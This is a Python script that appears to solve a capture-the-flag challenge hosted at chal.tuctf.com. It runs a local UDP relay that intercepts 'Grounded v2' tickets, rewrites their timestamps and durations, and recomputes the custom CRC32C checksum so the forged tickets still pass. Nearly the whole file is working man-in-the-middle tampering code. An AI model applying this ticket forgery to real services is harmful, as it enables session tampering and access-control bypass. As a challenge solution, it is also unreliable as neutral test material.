#!/usr/bin/env python3

from __future__ import annotations

import argparse
import select
import socket
import time

POLY = 0x82F63B78


def make_crc32c_table() -> tuple[int, ...]:
    table = []
    for value in range(256):
        crc = value
        for _ in range(8):
            crc = (crc >> 1) ^ (POLY if crc & 1 else 0)
        table.append(crc & 0xFFFFFFFF)
    return tuple(table)


CRC32C_TABLE = make_crc32c_table()


def grounded_v2_checksum(body: bytes) -> int:
    if len(body) != 12:
        raise ValueError("Grounded v2 checksum input must be exactly 12 bytes")

    crc = 0x002CD75C ^ CRC32C_TABLE[body[3] ^ 0x3F]
    for value in body[4:12]:
        crc = (crc >> 8) ^ CRC32C_TABLE[(crc ^ value) & 0xFF]
    return crc ^ 0xFFFFFFFF


def rewrite_ticket(packet: bytes, duration: int, refresh_timestamp: bool) -> tuple[bytes, int]:
    data = bytearray(packet)
    changed = 0
    search_from = 0

    while True:
        pos = data.find(b"DN\x02", search_from)
        if pos < 0:
            break
        search_from = pos + 3

        if pos + 16 > len(data):
            continue

        old_body = bytes(data[pos:pos + 12])
        stored_crc = int.from_bytes(data[pos + 12:pos + 16], "little")
        calculated_crc = grounded_v2_checksum(old_body)

        if stored_crc != calculated_crc:
            print(f"[!] DN v2 marker at offset {pos}, CRC32C mismatch; unchanged")
            continue

        old_timestamp = int.from_bytes(data[pos + 4:pos + 8], "little")
        old_duration = int.from_bytes(data[pos + 8:pos + 10], "little")
        new_timestamp = int(time.time()) if refresh_timestamp else old_timestamp

        data[pos + 4:pos + 8] = new_timestamp.to_bytes(4, "little")
        data[pos + 8:pos + 10] = duration.to_bytes(2, "little")

        new_body = bytes(data[pos:pos + 12])
        new_crc = grounded_v2_checksum(new_body)
        data[pos + 12:pos + 16] = new_crc.to_bytes(4, "little")

        print(
            "[+] Rewrote Grounded v2 ticket: "
            f"timestamp {old_timestamp} -> {new_timestamp}; "
            f"duration {old_duration}s -> {duration}s; "
            f"CRC32C {stored_crc:08x} -> {new_crc:08x}"
        )
        changed += 1
        search_from = pos + 16

    return bytes(data), changed


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Local UDP relay for inspecting Grounded v2 ticket behavior"
    )
    parser.add_argument("--host", default="chal.tuctf.com")
    parser.add_argument("--remote-port", type=int, default=7402)
    parser.add_argument("--listen-port", type=int, default=17402)
    parser.add_argument("--duration", type=int, default=120)
    parser.add_argument("--preserve-timestamp", action="store_true")
    args = parser.parse_args()

    if not 1 <= args.duration <= 120:
        parser.error("--duration must be between 1 and 120 seconds")

    try:
        remote_ip = socket.gethostbyname(args.host)
    except OSError as exc:
        print(f"[!] Could not resolve {args.host}: {exc}")
        return 2

    local = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    upstream = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    client_addr = None

    try:
        local.bind(("127.0.0.1", args.listen_port))
        upstream.connect((remote_ip, args.remote_port))

        print(f"[*] Listening on 127.0.0.1:{args.listen_port}")
        print(f"[*] Forwarding to {args.host} ({remote_ip}):{args.remote_port}")
        print(f"[*] Grounded v2 ticket duration: {args.duration}s")
        print("[*] Press Ctrl+C to stop")

        while True:
            readable, _, _ = select.select([local, upstream], [], [], 1.0)

            if local in readable:
                packet, client_addr = local.recvfrom(65535)
                packet, changed = rewrite_ticket(
                    packet,
                    args.duration,
                    refresh_timestamp=not args.preserve_timestamp,
                )
                if changed:
                    print(f"[+] Forwarding modified packet ({len(packet)} bytes)")
                upstream.send(packet)

            if upstream in readable:
                packet = upstream.recv(65535)
                if client_addr is not None:
                    local.sendto(packet, client_addr)

    except KeyboardInterrupt:
        print("\n[*] Relay stopped")
    except OSError as exc:
        print(f"[!] Network error: {exc}")
        return 1
    finally:
        local.close()
        upstream.close()

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
